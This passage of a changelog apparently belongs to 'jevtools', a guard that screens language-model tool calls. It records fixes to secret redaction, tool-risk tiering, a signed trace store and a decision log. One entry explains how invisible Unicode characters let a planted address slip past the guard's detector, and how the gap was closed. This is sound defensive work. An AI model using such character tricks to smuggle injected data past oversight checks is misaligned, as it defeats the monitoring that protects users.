  all, since `Redactor.occurring` read only the text) → the outward view writes such a marker bare
  (`{"pin":‹secret›}`, `context._canonical_shown`), so a reply that copies it gets the number back, and `occurring`
  reads a call's JSON-text arguments as the scrub reads them. The outward call is then not valid JSON; hiding only
  string tokens instead would have left a PIN in a numeric list (`[1,7351]`) in clear, as the whole-token pattern
  skips digit-grouped numbers. Residual (THREAT_MODEL §6, SECURITY.md): a model that quotes the bare marker, and
  the LangChain adapter, whose tool call `args` are a mapping and so hold a quoted marker.
- §3.5.1 / §14 NaN and Infinity in a history call: `canonical_str` raised, so `Router.decide` and `Guard.check`
  crashed → such arguments reach an LLM as the marker, as arguments that do not read as an object do (a secret may
  be inside, and `restore_in`'s "marked" then keeps every marker, so nothing is restored from it). The same values
  made `jevtools serve` answer 500 since 0.3, in the pending store's conversation key → `pending._arguments` hashes
  arguments with no canonical form as their text. A lone surrogate in a message still answers 500 there (fails
  closed; not in this review's scope).
- §3.8.5 invisible characters: `_unmasked` dropped `Cf` and five blank letters, so the combining grapheme joiner,
  variation selectors, Khmer inherent vowels, Mongolian free variation selectors and tags (category `Mn` or `Cn`)
  split a planted address, and `C6` and `_mark_relayed` missed it → `_unmasked` drops every
  `Default_Ignorable_Code_Point` (`router._IGNORABLE`, DerivedCoreProperties.txt of Unicode 15.0, checked against
  Perl's `\p{Default_Ignorable_Code_Point}` over every code point). U+1D159 MUSICAL SYMBOL NULL NOTEHEAD (`So`, not
  default-ignorable, drawn blank in common fonts) split the match too and joins `_BLANKS`.
- §3.8.5 other no-match words: `match: false`, `matches: 0`, `match_count: 0` and a no-match under `result` still
  confirmed the planted id → `_no_match` reads `_MATCH_COUNTS` like `_MATCH_FLAGS` and a mapping under a
  `_NOTHING_STATUS_KEYS` key that says it matched nothing.
- §3.3.2 joined reads, again: a word later than the first joined one counted as unknown only if it was in
  `JOINED_WRITES`, so a read verb joined to another known verb hid an unknown verb after it
  (`get_and_fetch_then_capture`, `search_and_get_then_finalize`) → an unknown word that is none of `JOINED_READS`
  is unknown wherever it stands when it is joined after `then` or after a verb (a known one or one of
  `JOINED_READS`). Joined after a noun it still leaves the name a read (`list_repos_and_tags`, which a round-two
  test pins, and so `get_order_and_capture`: no structural rule tells the two apart). No tool of the bundled
  catalogs (the six app-bench domains, p2a's 270 tools, the golden catalogs, the vendored BFCL sample and the τ²
  tool names) changes tier.
- Registry number cues: the 64-character window could start inside a word, so `pia|no 1100` read as `no. 1100` →
  a word the window cuts is dropped.
- Tests: `tests/serve/test_fallback_outward.py` pinned that an unrestored call passes through byte for byte (an
  ASCII-escaped marker kept its escapes); it asserts the re-encoded form now.

## Operability: decision log and trace store (2026-12-08)

What an operator of `jevtools serve` needs to answer "what did it decide, for whom, and can I prove it": every
decision's trace stored before the answer leaves, one log line per request, and the CLI reading both. No golden case
configures a store, so no fixture moves; `Trace.to_doc`/`to_json`, `Decision.to_doc`, `x_jev`, qids and templates
are unchanged.

### §3.9 / §9.1 the trace store is stored inside the flow, before the card

- §9.1 `Router(trace_store=)` was called by the drivers after the flow had remembered the decision's card and spent
  the answered one, so a failing `put` left an undelivered card resumable in process (and a sibling of its call
  spent in a shared pending store); its exception escaped as itself, a traceback quoting the store's text, and in
  `adecide` it ran on the event loop → `_finish` yields a `_Store` effect between `_assemble` (the decision and its
  card built) and `_commit` (the card remembered, its siblings spent, the feedback card kept, the answered card
  spent). The sync driver calls `put`; the async driver awaits `aput` when the store defines it, else calls `put` on
  the loop as before. A failed put raises `TraceStoreError` from inside the flow, `from None`, carrying the exception
  type (`cause_type`), the trace and decision ids, the outcome and the rule, never the store's text; it is logged as
  a warning with the type alone. Nothing of the decision is committed. A resume claim is released as for any other
  exception; what claiming a card did in a shared pending store (the call's mark rewritten to the answered card)
  stands, as it does for any exception out of a resume, and the adapters' own `PendingStore` handling of a resumed
  card is unchanged. The answered card stays live and answerable. So does the in-process spend of the answered card's
  siblings (the other live cards of its call), which the claim makes before the flow runs: they stay spent by the
  answered card, which remains the call's one live card (review of op/integrate; the docs had said no sibling is
  spent).
- The verdict on a confirm card (`feedback`) was written when a resume started, so a resume that then raised (a
  trace store that failed, a selection that is no option, a fault in jevtools' code) had labelled the card and
  dropped it → the verdict is written once the resumed decision is stored, before it is committed; a resume that
  raises writes none and keeps the card, so the next answer labels it once. Found by
  `tests/property/test_fail_closed.py::test_a_failing_trace_store_returns_no_decision_and_commits_no_card`.
  Amended (review of op/integrate): the rollback ran only for an exception thrown into the flow; one raised by an
  effect (a backend's propagating error such as a cassette miss, a filler, an escalator, a cancellation while
  `aresume` awaits Jev) left the flow suspended until garbage collection, its verdict in place to label the next
  answer and the answered card put back afterwards → `Router._drive`/`_adrive` close the flow in a `finally`, as
  `Agent._drive` does, so the rollback runs at once, inside the resume's claim. Amended (review of op/integrate-r1):
  the verdict was written after the store but before the commit, so a commit that raised (a shared pending store's
  read or write failing in `_remember`, `sqlite3.OperationalError: database is locked`) put the card back with its
  verdict already in the log, and the retry labelled the card a second time (`['edited', 'accepted']`) → the verdict
  is written last, once the resumed decision is stored and committed, and dropped from `_verdicts` only once written;
  the rollback puts the card back only while its verdict is unwritten (and its id not spent). A feedback log that
  raises therefore leaves a committed decision unreturned (the card it raised live, the answered one spent, so a
  retry of the answered id names the live card); its verdict is unwritten, so a card that is still live is labelled
  once by its next answer. Test: `tests/unit/test_router.py::
  test_a_commit_failure_on_a_resume_writes_no_verdict_and_keeps_the_card`.
- `TraceStore` (`put`, the §9.1 name) and `ReadableTraceStore` (`get`) are runtime-checkable protocols in
  `jevtools.trace_store`; a duck store with only `put` keeps working. `DirectoryTraceStore` is the reference store:
  `<root>/<YYYY-MM-DD, UTC>/<trace_id>.<first 12 hex of sha256>.json` holding exactly `trace.to_json()`, written to
  a temporary file and renamed into place (optionally fsynced, the directory too), files `0600` and directories
  `0700`, opened with `O_NOFOLLOW`/`O_EXCL`; it refuses a root that is a symlink, not a directory, owned by another
  user or writable by group or others, and reports (never follows) a symlinked or unreadable record. `get` returns
  every record under an id, oldest first: a click retried after a lost answer stores the same id twice, and a reader
  must see both. `prune(older_than)` removes whole day directories. Amended (review of op/integrate): a record the
  store could not read (mode 000, an I/O error) raised its `OSError` out of `records`, `get` and `card_chain`, so
  `jevtools explain|verify --store` stopped at it and listed no other record → it is a problem naming the file and the
  error's type (`… is not readable (PermissionError)`), never its content, as a symlinked one is. Amended (review of
  op/integrate-r1): the same held for a day directory (`lstat`/`listdir` unguarded), so one unreadable day hid the
  id's records in every other day → a day directory the store cannot read is a problem naming it and the error's type
  (`<root>/<day> is not readable (PermissionError)`), and one pruned between listing the root and reading it
  (`FileNotFoundError`) is skipped, as a record removed meanwhile is. Tests: `tests/unit/test_trace_store.py::
  test_directory_store_reports_an_unreadable_day_directory_as_a_problem`,
  `::test_directory_store_reports_a_day_directory_pruned_meanwhile_as_gone`.

### §7.2.4 the proxy stores every decision's trace before it answers

- §7.2.4 named no record of what the proxy decided beyond the answer itself → `[serve.traces] path` (relative to the
  configuration file; `fsync = true` by default) stores every decision's trace, `Router.check` decisions of fallback
  calls included, through the router's `_Store` effect, so no answer leaves without its record. Traces are signed
  with the key `[serve] trace_key_env` names (at least 16 characters). The trace key must be a key of its own: the
  proxy refuses to start when it is equal to the id key, the feedback key or any bearer token, or either is a prefix
  of the other, so a holder of one secret never holds the signing key. Relations between the other keys (the id key
  against a token, say) are not checked here. Without a key the proxy warns at startup that traces are stored
  unsigned. The feedback key is loaded, and an unset or short one refused, only when `feedback_log` is set, as in
  0.4.0; without a feedback log a trace key is compared with the variable's key only if it holds one (review of
  op/integrate: loading it unconditionally refused to start a config naming `feedback_key_env` without a log or the
  variable, the sample config's shape).
- A store that fails answers 503 `server_error`, `trace_store_unavailable` ("the decision could not be recorded;
  nothing was executed"), never forwarded to `fallback_llm`: forwarding would answer the turn with no record of the
  decision. A `tools = "all"` fallback call whose `Router.check` cannot be stored is listed in
  `x_jev.checked_calls` with outcome `error` and not relayed. `/healthz` (authenticated) reports `traces` and
  `traces_signed`.

### §7.2.4 the decision log

- §7.2.4 had no log an operator could count or alert on → one JSON line (`v = 1`) per chat completion request,
  marked by the route (`chat`, from a closed vocabulary), never the path, and one per front-door refusal on any
  path: `ts`, `event` (`decision`, `fallback`, `error`, `refused`), `request_id` (also sent as `x-request-id` on
  every answer), the client's `X-Request-ID` (kept when printable and short), `principal` (the token's name; `none`
  logs null; a `tag` mode is left for later), `auth` (`missing`, `malformed`, `invalid`), `route`, `method`,
  `status`, `code`, `latency_ms`, `stream`, `model`, `backend`, `test_double`, the decision record (ids, endpoint
  `decide`/`click`/`resume`, outcome, rule, tool, tier, confidence, bottleneck, caps, flags, per-slot `p`, stakes and
  channel, rounds, usage, Jev latency, policy version, catalog hash, and whether its trace was stored and signed),
  backend failures by type and status, the fallback's reason, counts and checks, and an error's type.
- A line holds no argument value and nothing computed from one: not the idempotency key (`sha256(trace_id ‖ name ‖
  arguments)`, whose other inputs are in the line, so a reader could confirm a guessed payee or amount), not a call
  id, not the trace's digest; no message text, token, profile secret, raw path or `Host`. The client strings it
  keeps (`model`, `X-Request-ID`, a tool name) are scrubbed of every token and profile secret (the configured
  profile's and the request's) and then capped at 128 characters, so a cut never leaves a secret's prefix; strings
  that arrive before the request's redactor exists are logged null.
- `[serve.log] decisions` is `logger` (the default: INFO on `jevtools.serve.decisions`, silent under default
  logging), `stderr`, `stdout`, `off` or a file path (appended with `O_APPEND`, created `0600`, a symlink, a file of
  another owner or one readable by group or others refused at startup). Streams and files are written by one writer
  thread from a bounded queue (10,000 lines; a dropped line is counted in `/healthz` `decision_log_dropped`); a
  callable sink, and the logger, run where the request ends, on the event loop. A sink that fails never changes an
  answer and is warned about at most once a minute, by exception type.

### §7.2.4 the decision log takes the record view

- (merge of the explain and the trace-store pieces, 2026-12-08) The decision record took `decision.bottleneck.slot`,
  the requester's view: a check refusal's slot is an argument key the proposer wrote, and that view keeps a guessable
  profile secret there as written ("§9.1 / §14 a check refusal's bottleneck"). The proxy's scrub hid it,
  but only because the scrub was built from the same profile → the record takes the record view
  (`Decision._record_bottleneck`, what `repr`, `str` and `to_doc(redacted=True)` show: every profile secret the
  decision hides is the marker, and for a decision rebuilt from a dump the trace's own, redacted when it was built),
  and the scrub runs on top. A decision rebuilt with `model_validate(model_dump())` holds its trace as a document; the
  record read it as a `Trace` and raised, and now reads it with `explain.readable_trace`. A trace read back from a
  store (`DirectoryTraceStore.get`, `jevtools explain --store`) explains exactly as the decision's own trace does, and
  `Decision.explain(policy)` opens with it under the policy that decided. `tests.support.record_texts` adds the
  decision record, built with a scrub that knows no profile secret, so every leak test of a decision's records
  (`test_secret_redaction`, `test_critical_click_secrets`, `test_secret_outward`, the property test of
  `test_secrets.py`) covers the log line too. Tests: `tests/unit/test_records_interplay.py`,
  `tests/serve/test_records_interplay.py`.

### §3.9 the CLI reads traces from a store

- `jevtools explain` and `verify` took a trace file only → both take a trace id with `--store DIR` and read every
  record under it. `verify` follows a click to the card it answered (`tr_` of the click's `resumed_from`) and on
  through the cards that card answered (`jevtools.trace_store.card_chain`, at most `MAX_CARD_CHAIN`). With
  `--key-env VAR` a record that fails its signature is reported and fails the run (exit 1), and the card used is the
  oldest record of the identical ones that verify; without a key `--trusted-store` is required, and the run checks
  consistency only, saying so. A click whose card cannot be established (missing, looping, differing records) exits
  1; there is no flag to pass it anyway.
- §3.9 a card raised again is one card (review of op/integrate-r1): `card_identity` left out `created_at` and
  `signature` only, but a card raised again (the client resends the request whose answer it lost) gets the same ids
  from the same answers while the router times each Jev call anew, so the two stored records differed in
  `rounds[].calls[].latency_ms`, `card_chain` reported "records that differ" and `verify --store` failed a valid
  click → each call's transport measurements (`trace_store.CALL_MEASUREMENTS`: `latency_ms`, `retries`), which no id
  or hash covers, are left out of the identity too. Anything else that differs (a note, a binding, the outcome, a
  request or response hash) still splits the records. Test: `tests/unit/test_cli.py::
  test_verify_from_the_store_holds_a_re_raised_card_measured_at_another_latency_to_one_card`.
